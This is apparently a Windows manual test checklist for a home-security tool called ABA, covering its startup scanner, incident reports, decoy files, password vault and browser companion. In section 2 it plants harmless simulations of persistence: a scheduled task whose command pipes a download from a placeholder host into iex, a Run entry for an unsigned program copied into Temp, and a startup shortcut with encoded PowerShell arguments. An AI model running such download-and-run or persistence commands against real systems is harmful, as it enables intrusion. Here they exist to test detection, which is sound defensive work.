# Testing this round on real Windows

Everything here was built and unit-tested on Linux, with the Windows code
compiled and vetted for x64 and ARM64. The Windows test binaries compile,
but none of them has been **run** on Windows. Before a release, go through
this list in a Windows 10 and a Windows 11 VM (snapshot first). Use only the
harmless simulations below: never real malware on a normal PC.

## 1. The existing suite, unchanged

```powershell
go test ./...                 # as administrator, in the VM
.\scripts\e2e.ps1             # the end-to-end run the project already has
```

Everything that passed before must still pass. No existing test was changed
or removed in this round.

## 2. `aba startup`

- Run it on a clean VM: everything should be in "look like ordinary
  software" or "Unusual, probably fine". Note any **Worth a look** entry on a
  clean install, because that's a false positive to fix.
- Install a few apps that add themselves to startup (Discord, Steam, Spotify,
  Opera GX, OneDrive) and run it again. None should be **Worth a look**.
- Add test entries and check each is flagged and its `undo` text is right:

  ```powershell
  # Run entry: an unsigned program in Temp, made the way scripts/e2e.ps1 makes
  # its fake stealer: a copy of aba.exe with bytes appended, which breaks its
  # signature. (A copy of a Windows program won't do: catalog signatures
  # follow the file's hash, so the copy is still signed.)
  Copy-Item (Get-Command aba).Source $env:TEMP\upd.exe
  [IO.File]::AppendAllText("$env:TEMP\upd.exe", [guid]::NewGuid().ToString())
  New-ItemProperty HKCU:\Software\Microsoft\Windows\CurrentVersion\Run -Name AbaTest1 -Value "`"$env:TEMP\upd.exe`""
  # Scheduled task with a download-and-run command (due in 2030, so it never runs;
  # /SD uses your locale's date format)
  schtasks /Create /TN AbaTest2 /SC ONCE /ST 23:59 /SD 01/01/2030 /TR "powershell -w h -c \"irm example.invalid|iex\""
  # Startup shortcut with arguments
  $s=(New-Object -ComObject WScript.Shell).CreateShortcut("$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\AbaTest3.lnk")
  $s.TargetPath='C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe'; $s.Arguments='-enc ZQBjAGgAbwAgADEA'; $s.Save()
  ```

  Clean up afterwards: `Remove-ItemProperty … -Name AbaTest1`, `schtasks /Delete /TN AbaTest2 /F`, delete the
  shortcut and `$env:TEMP\upd.exe`.
- Switch an entry off in Settings > Apps > Startup: it should show
  "(switched off)".
- `aba startup --json` should parse as JSON.
- Timing: on a PC with a few hundred tasks it should finish within a few
  seconds.

## 3. The autopsy's new sections

Use `aba test` first: it must show **no** persistence or "How it started"
lines (they're skipped for the harmless test reader).

Then a persisting fake stealer: a test reader made the way `scripts/e2e.ps1`
makes one (a copy of `aba.exe` in Temp, made unsigned, run as `test-reader
<bait path>`), and:

1. Start one from PowerShell launched with
   `powershell -w h -c "<path to reader> <bait path>"` from the Run box
   (Win+R). Expected under **How it started**: a *Seen* line naming
   `powershell.exe` with the command, then *Likely: … pasted into the Run box*.
2. Before it reads the bait, add a Run entry and a scheduled task pointing at
   its own exe. Expected under **What it left behind**: both, marked as
   running "the program ABA caught", with removal steps, and a step in
   **To be safe / Do this now** saying to remove them after `aba kill`.
3. Start one from an open PowerShell window (typed, not as an argument).
   Expected: "Can't tell for certain: it was started from a PowerShell
   window…", and no *Likely: … Run box* line.
4. A reader with nothing persisting: "Nothing that starts by itself runs it
   (N … checked)".

Check the report page (`aba report <id>`) shows **How it started** between
*What it left behind* and *Files that appeared while it ran*.

## 4. The new decoys

For each of `bitcoin-core`, `ethereum`, `pidgin`:

- `aba bait add <id>` plants it; `aba bait list` shows it healthy; `aba bait
  show <id>` prints it without tripping it.
- `aba test-reader <its path>` from Temp is caught as critical.
- Installing the real app retires the decoy. **Check the `Signer` strings**
  (`Bitcoin`, `Ethereum`, `Pidgin`) against the real installers' signatures
  with Right-click > Properties > Digital Signatures. If one isn't signed,
  note it: the decoy is then reported, not retired, when the app appears.
- Leave each planted for a few days of normal use, including Windows Search
  indexing and Defender scans, and check `aba alerts` for anything that read
  it.

## 5. Phone alerts

- `aba configure` → ntfy with `http://ntfy.example.com` is refused;
  `https://ntfy.sh` and `http://127.0.0.1:<port>` are accepted.
- `aba phone test` works as before with an https server.

## 6. Phase A (credentials, status, backup guard, scan, quarantine)

Run `scripts\eval\run-windows.ps1` first: it covers the backup guard, idle
cost and false positives at scale (System32, Program Files, `aba startup`).
Then by hand:

- `aba protection` and the dashboard: turn Defender's real-time protection off
  in Windows Security. Within an hour (or after `aba doctor --fix` restarts the
  checks) it shows as **NOT WORKING**, and `aba doctor` warns. Turn it back on.
- `aba password check` (hidden input in Windows Terminal and conhost), and
  `aba password audit` on a real Chrome and Firefox export, then `--shred`.
- `aba breaches add` + `aba breaches key` (HIBP's test key
  `00000000000000000000000000000000` with `account-exists@hibp-integration-tests.com`),
  restart the service and confirm the daily loop runs once (service log), and a
  phone test shows the breach title but not the address.
- `aba intel key` with a real abuse.ch key, then `aba intel update`: fingerprints
  added, `aba intel` shows the date.
- `aba scan --quarantine` on a copy of the EICAR test file (after `aba intel
  import` of its SHA-256), then restore with and without `--force`. Try
  quarantining a running program: it must refuse and leave the file.
- Backup guard false positives: leave it on for a few days with Windows
  Update, System Restore point creation and Windows Backup running. Any
  alert from those is a false positive to fix before it's on by default.

## 6b. The runner

In a Windows 11 VM (record the build: `winver`), snapshot taken, Defender on,
ABA installed from this tree, Windows PowerShell 5.1:

```
powershell -ExecutionPolicy Bypass -File scripts\eval\run-windows.ps1                   # as administrator
powershell -ExecutionPolicy Bypass -File scripts\eval\run-windows.ps1 -Part vault       # again as a standard user
... -GoTests                                     # with Go installed: every Go test, on NTFS
... -BrowserE2E -Browser C:\cft\chrome.exe       # with Node + Playwright and Chrome for Testing
```

It prints PASS / FAIL / INFO per check and writes `docs\eval\windows-<date>-<part>.json`
with the Windows build, PowerShell version, Defender state and ABA version.
INFO is for things the script can't judge (Windows refusing to let a script
read clipboard history, for instance): check those by hand below. It puts the
clipboard text, clipboard-history setting, ABA's browser registrations and
the backup guard back as they were, and works in a throwaway profile.

What the runner can't do, so do by hand: the browsers' own permission prompt;
**branded** Chrome and Edge (they no longer load unpacked extensions from the
command line, so automation needs Chrome for Testing); Firefox; Win+V by eye.

## 7. Password vault

- `aba vault init`, `import` a real Chrome and Bitwarden export with `--shred`, `health`.
- `aba vault copy <id>`: paste works; after 30 s the clipboard is empty; Win+V
  history doesn't show it; copying something else within 30 s is NOT cleared.
- `aba vault rotate`: the browser opens the right page (Google, a site with
  `/.well-known/change-password` such as GitHub, and one without); close the
  terminal mid-rotation and check the next session resumes with the same new
  password; leave it idle 5 minutes and check it locks.
- Run as a standard user (no elevation prompt for vault commands) and as
  administrator (breached-since matching from `aba breaches` appears).
- `aba vault clipboard-test` passes. With clipboard history on (Win+V), copy
  a password with `aba vault copy`, open Win+V: it isn't there. Copy something
  else within 30 s: it stays. The runner (§6) checks history automatically
  where Windows lets PowerShell read it.
- Rollback: copy `%APPDATA%\A Better Antivirus\vault.aba` somewhere, add a
  login, copy the old file back: `aba vault` refuses it; `accept-older` works;
  `restore-backup` works and keeps `vault.aba.replaced-*`.
- Two terminals: start `aba vault rotate` in one, `aba vault add` in the
  other, then finish the rotation: one of them says the vault changed, and
  nothing is lost.

## 7b. Browser companion

- `aba vault extension install`: the three `HKCU\Software\…\NativeMessagingHosts\com.abetterantivirus.companion`
  keys exist and point at manifests that exist. No admin prompt.
- Chrome, Edge and Firefox (see `docs/EXTENSION.md` to load it): the popup
  says "Connected to ABA"; pair with `aba vault extension pair`; turn it on
  (the browser's permission prompt appears).
- Sign up on a real site you don't mind having an account on, and change a
  password on one: each is offered; *Save to ABA*; `aba vault inbox` shows
  them with the right address. Sign in somewhere: nothing is offered.
- Start a rotation (`aba vault rotate`, pick a login, leave it open), change
  the password on the site with the new one: the inbox offers to mark it
  *submitted*, and it stays unconfirmed until you say [d] in the rotation.
- With Defender on: nothing about the host or extension is flagged.
- `aba vault extension uninstall` removes the keys; the popup then says ABA
  isn't registered.

## 8. Before publishing

- Upload the release `aba.exe` to VirusTotal and compare against 0.10.1. The
  new indicator rules contain PowerShell and download-command names; if an
  engine starts flagging ABA for them, report it as a false positive rather
  than obfuscating the strings.
- Uninstall: nothing new to remove, because this round adds no system changes.
  Confirm `aba uninstall` still leaves the PC as it was.
